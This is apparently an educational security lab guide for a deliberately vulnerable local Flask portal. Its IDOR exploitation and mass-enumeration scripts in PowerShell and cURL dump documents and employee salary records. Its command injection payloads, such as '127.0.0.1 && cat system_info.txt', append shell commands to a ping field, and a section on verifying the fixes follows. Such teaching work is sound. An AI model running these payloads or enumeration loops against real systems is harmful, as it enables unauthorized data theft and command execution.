# Lab: Exploiting & Defending IDOR and OS Command Injection

**Target Application:** CorpPortal (Internal Employee Workspace & IT Helpdesk)  
**Tech Stack:** Python 3, Flask, SQLite  
**URL:** `http://127.0.0.1:5000`

---

## 1. Lab Overview & Objectives

This lab provides hands-on, step-by-step experience with two critical web application vulnerabilities:

* **IDOR (Insecure Direct Object Reference)** — *OWASP Top 10:2025 A01 (Broken Access Control)*
* **OS Command Injection** — *OWASP Top 10:2025 A05 (Injection)*

By the end of this lab, you will be able to:
1. Exploit a visible **IDOR** manually by modifying URL query parameters (`GET`) directly in your browser.
2. Reproduce and inspect single **IDOR** requests (both `GET` and hidden `POST` JSON bodies) using command-line tools (**PowerShell / cURL**).
3. Perform automated mass enumeration using CLI loops.
4. Identify and exploit **OS Command Injection** by bypassing client-side validation.
5. Verify server-side mitigations using **`SECURE MODE`** and inspect blocked events in the **Security Audit Log**.

---

## 2. Application Layout

To keep all features realistic within a single enterprise portal, the application is organized into three logical workspaces:

| Workspace | Route | Feature | Security Focus |
| :--- | :--- | :--- | :--- |
| **Employee Workspace** | `/drive` | Document Storage (`GET /drive/download`) | Visible IDOR in URL query parameter |
| **Employee Workspace** | `/profile` | Personal Profile (`POST /api/profile`) | Hidden IDOR in JSON body |
| **IT Helpdesk** | `/network-check` | Network Connectivity Check (`POST /api/ping`) | OS Command Injection (Client-side validation bypass) |
| **Security & Admin** | `/logs` | Security Audit Log | Real-time monitoring of `ALLOWED` / `BLOCKED` events |

A global mode toggle (**`VULNERABLE MODE`** ↔ **`SECURE MODE`**) is located on the top navigation bar.

---

## 3. Environment Setup

### 3.1. Start the Lab Application

Open a terminal in the project root directory and run:

```bash
pip install flask
python seed_db.py
python app.py
```

Open your browser and navigate to `http://127.0.0.1:5000`.

### 3.2. Test Credentials

* **Standard Employee (Attacker Account, `id=1`):** `hai` / `hai123`
* **Manager / Target Account (`id=2`):** `an` / `an123`
* **Initial State:** Ensure the navbar toggle is set to **`VULNERABLE MODE`**.

---

## 4. Exploitation Walkthrough

Each task follows a natural progression: **manual single exploitation first → CLI inspection → automated mass enumeration**.

---

### Task 1: IDOR in GET Request (`GET /drive/download`)

#### Step 1 — Manual Exploitation in the Browser (Primary Method)
1. Log in as `hai` / `hai123`.
2. Navigate to **My Drive** (`/drive`).
3. Click **View** or **Download** on one of your own documents (for example, `file_id=1`).
   *(Tip: If the download happens automatically and you want to see the URL, press **F12 → Network**, click the download button again, right-click the `/drive/download?file_id=1` request, and select **Open in new tab**).*
4. Copy the download URL from the browser. If the download starts automatically, copy the request URL from **F12 → Network** as described above.
5. Paste the copied URL into the browser's URL field. It should look like this:
   ```text
   http://127.0.0.1:5000/drive/download?file_id=1
   ```
6. In the pasted URL, replace `file_id=1` with `file_id=3`:
   ```text
   http://127.0.0.1:5000/drive/download?file_id=3
   ```
7. Press **Enter** to open the modified URL.
8. Observe that the server returns another employee's document without checking ownership.

#### Step 2 — Single Request via CLI (Alternative Method)
You can also authenticate in your terminal to inspect the raw response and HTTP status code directly.

**Windows PowerShell:**
```powershell
# Authenticate and save the session cookie
$session = New-Object Microsoft.PowerShell.Commands.WebRequestSession
Invoke-WebRequest -Uri "http://127.0.0.1:5000/login" -Method POST -Body @{username="hai"; password="hai123"} -WebSession $session | Out-Null

# Fetch a single unauthorized document (file_id=3)
Invoke-WebRequest -Uri "http://127.0.0.1:5000/drive/download?file_id=3" -WebSession $session -UseBasicParsing | Select-Object -ExpandProperty Content
```

**Linux / macOS / Git Bash:**
```bash
# Authenticate and save cookie
curl -s -c cookies.txt -d "username=hai&password=hai123" http://127.0.0.1:5000/login -o /dev/null

# Fetch a single unauthorized document (file_id=3)
curl -s -b cookies.txt "http://127.0.0.1:5000/drive/download?file_id=3"
echo ""
```

#### Step 3 — Automated Mass Enumeration (Auto)
Once single access works, loop through `file_id` `1` to `45` to extract the entire document repository.

**Windows PowerShell:**
```powershell
1..45 | ForEach-Object {
    $fid = $_
    try {
        $r = Invoke-WebRequest -Uri "http://127.0.0.1:5000/drive/download?file_id=$fid" -WebSession $session -UseBasicParsing
        Write-Host ("File ID {0:D2} -> [{1}] {2}" -f $fid, $r.StatusCode, $r.Content.Trim()) -ForegroundColor Cyan
    } catch {
        Write-Host ("File ID {0:D2} -> [403 BLOCKED] Access denied" -f $fid) -ForegroundColor Red
    }
}
```

**Linux / macOS / Git Bash:**
```bash
for i in $(seq 1 45); do
  echo "=== File ID $i ==="
  curl -s -b cookies.txt "http://127.0.0.1:5000/drive/download?file_id=$i"
  echo ""
done
```

---

### Task 2: IDOR in POST Request (`POST /api/profile`)

The Personal Profile page sends `user_id` in the JSON body of a POST request to `/api/profile`. The server must verify that the requested profile belongs to the signed-in user.

#### Step 1 — Single Unauthorized Request
For this task, sign in as Manager `an` (`an123`, ID 2). Request employee `hai`'s profile (`user_id: 1`) to check whether the server allows access to another user's data.

**Windows PowerShell:**
```powershell
$session = New-Object Microsoft.PowerShell.Commands.WebRequestSession
Invoke-WebRequest -Uri "http://127.0.0.1:5000/login" -Method POST -Body @{username="an"; password="an123"} -WebSession $session | Out-Null
$singleBody = @{user_id = 1} | ConvertTo-Json
Invoke-RestMethod -Uri "http://127.0.0.1:5000/api/profile" -Method POST -Body $singleBody -ContentType "application/json" -WebSession $session
```

**Linux / macOS / Git Bash:**
```bash
curl -s -c cookies.txt -d "username=an&password=an123" http://127.0.0.1:5000/login -o /dev/null

curl -s -b cookies.txt -X POST http://127.0.0.1:5000/api/profile \
     -H "Content-Type: application/json" \
     -d '{"user_id": 1}'
echo ""
```

#### Step 2 — Automated Mass Enumeration (Auto)
Loop through `user_id` `1` to `30` to dump all employee records.

**Windows PowerShell:**
```powershell
1..30 | ForEach-Object {
    $id = $_
    $body = @{user_id = $id} | ConvertTo-Json
    try {
        $res = Invoke-RestMethod -Uri "http://127.0.0.1:5000/api/profile" -Method POST -Body $body -ContentType "application/json" -WebSession $session
        Write-Host ("ID {0:D2} -> [200 OK] {1} | Dept: {2} | Salary: {3}" -f $id, $res.full_name, $res.department, $res.salary) -ForegroundColor Green
    } catch {
        Write-Host ("ID {0:D2} -> [403 BLOCKED] Access denied" -f $id) -ForegroundColor Red
    }
}
```

**Linux / macOS / Git Bash:**
```bash
for i in $(seq 1 30); do
  echo -n "ID $i -> "
  curl -s -c cookies.txt -d "username=an&password=an123" http://127.0.0.1:5000/login -o /dev/null

curl -s -b cookies.txt -X POST http://127.0.0.1:5000/api/profile \
       -H "Content-Type: application/json" \
       -d "{\"user_id\": $i}"
  echo ""
done
```

---

### Task 3: OS Command Injection (`POST /api/ping`)

#### Step 1 — Observe Client-Side Validation
1. Open the IT Helpdesk page (`/network-check`) in your browser.
2. Enter `127.0.0.1 && whoami` and click **Check Connectivity**.
3. Notice that the browser's JavaScript validation blocks the special characters before sending the request.

#### Step 2 — Bypass Validation via CLI
Send the payload directly to the backend API using the command line, completely bypassing the frontend JavaScript check.

**Windows PowerShell:**
```powershell
$payload = @{host = "127.0.0.1 && type system_info.txt"} | ConvertTo-Json
try {
    $res = Invoke-RestMethod -Uri "http://127.0.0.1:5000/api/ping" -Method POST -Body $payload -ContentType "application/json" -WebSession $session
    Write-Host $res.output -ForegroundColor Yellow
} catch {
    Write-Host "[400 BAD REQUEST] Blocked by server-side validation" -ForegroundColor Red
}
```

**Linux / macOS / Git Bash:**
```bash
curl -s -b cookies.txt -X POST http://127.0.0.1:5000/api/ping \
     -H "Content-Type: application/json" \
     -d '{"host": "127.0.0.1 && cat system_info.txt"}'
```

> **Tip:** You can also test `whoami`, `dir` (Windows), or `ls` (Linux/macOS) to inspect the server execution context.

---

## 5. Defense Verification (`SECURE MODE`)

1. Click the toggle button on the top navigation bar to switch to **`SECURE MODE`**.
2. Repeat the manual URL edit in Task 1 and re-run the CLI commands from Section 4 (press the up arrow `↑` in your terminal).
3. Confirm the expected defensive behaviors:
   * `GET /drive/download` → **`403 Forbidden` / `404 Not Found`** (server checks `owner_id` and uses non-guessable `UUIDv4` identifiers).
   * `POST /api/profile` → **`403 Forbidden`** (server verifies requested `user_id == session['user_id']`).
   * `POST /api/ping` → **`400 Bad Request`** (server enforces strict allowlist regex validation and runs subprocess with `shell=False`).
4. Open **`/logs`** in your browser to verify that all unauthorized attempts are logged as **`BLOCKED`**.

---

## 6. Lab Report Questions

1. Why does relying on client-side (JavaScript) input validation fail to stop OS Command Injection?
2. Why is using `UUIDv4` alone insufficient to fix IDOR without server-side ownership checks?
3. Explain the difference between **Authentication** and **Authorization** using the `POST /api/profile` vulnerability as an example.
4. How does switching from `shell=True` to `shell=False` with an argument array prevent command separator injection?
